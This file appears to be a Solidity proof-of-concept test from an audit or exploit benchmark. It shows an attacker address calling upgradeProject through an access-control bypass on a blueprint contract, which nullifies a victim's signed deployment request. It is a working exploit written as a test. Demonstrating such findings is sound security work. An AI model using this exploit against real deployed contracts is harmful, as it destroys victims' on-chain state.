// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_421_L04_r1 is ExhibitHarness {
    function _createSignedProject(bytes32 pid) private {
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address relayer = address(0xB0B);
        vm.prank(relayer);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
    }

    function _deploymentCount(bytes32 pid) private view returns (uint256) {
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        return ids.length;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address attacker = address(0xBAD);
        _attacker(attacker);

        address signer = vm.addr(0xA11CE);
        _victim(signer);

        bytes32 pid = keccak256("L04-project");
        _createSignedProject(pid);

        assertEq(_deploymentCount(pid), 1, "deployment request not created");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(_deploymentCount(pid), 0, "deployment request not nullified");
    }
}
